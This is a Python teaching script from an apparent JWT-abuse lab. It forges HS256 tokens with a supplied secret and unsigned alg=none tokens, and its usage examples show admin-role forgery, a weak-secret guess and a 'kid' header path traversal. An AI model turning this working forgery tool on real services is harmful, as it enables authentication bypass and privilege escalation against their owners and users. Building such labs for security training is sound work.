#!/usr/bin/env python3
"""Forge JWTs for the local lab attacks (standard library only).

Teaching helper for token-abuse-playground: builds HS256 or alg=none tokens
against the lab's own endpoints. Never point it at systems you do not own.

Examples:
  python3 scripts/forge_token.py --alg none --claim sub=alice --claim role=admin
  python3 scripts/forge_token.py --secret supersecret --claim role=admin
  python3 scripts/forge_token.py --secret KEY \\
      --header '{"kid":"../notes/public_notes.txt"}' --claim role=admin
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import sys
from datetime import datetime, timedelta, timezone


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def compact(obj: dict) -> bytes:
    return json.dumps(obj, separators=(",", ":")).encode("utf-8")


def parse_claim_value(value: str):
    try:
        return json.loads(value)
    except json.JSONDecodeError:
        return value


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Forge a JWT for the local lab (stdlib only).")
    parser.add_argument("--secret", default="", help="HMAC signing secret used with HS256")
    parser.add_argument("--alg", choices=("HS256", "none"), default="HS256")
    parser.add_argument(
        "--header",
        default="",
        help="JSON header overrides, for example '{\"kid\":\"lab_key_1\"}'",
    )
    parser.add_argument("--payload", default="", help="Full JSON payload; overrides --claim values")
    parser.add_argument(
        "--claim",
        action="append",
        default=[],
        metavar="KEY=VALUE",
        help="add a claim, repeatable (values are parsed as JSON when possible)",
    )
    parser.add_argument(
        "--exp-offset",
        type=int,
        default=600,
        help="seconds from now for the exp claim; negative means already expired",
    )
    return parser


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)

    header = json.loads(args.header) if args.header else {}
    header.setdefault("typ", "JWT")
    header["alg"] = args.alg

    now = datetime.now(timezone.utc)
    if args.payload:
        payload = json.loads(args.payload)
    else:
        payload = {"iat": int(now.timestamp())}
        for claim in args.claim:
            key, _, value = claim.partition("=")
            payload[key] = parse_claim_value(value)
        payload.setdefault(
            "exp", int((now + timedelta(seconds=args.exp_offset)).timestamp())
        )

    header_b64 = b64url(compact(header))
    payload_b64 = b64url(compact(payload))
    if args.alg == "none":
        signature = ""
    else:
        signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
        digest = hmac.new(args.secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
        signature = b64url(digest)
    print(f"{header_b64}.{payload_b64}.{signature}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
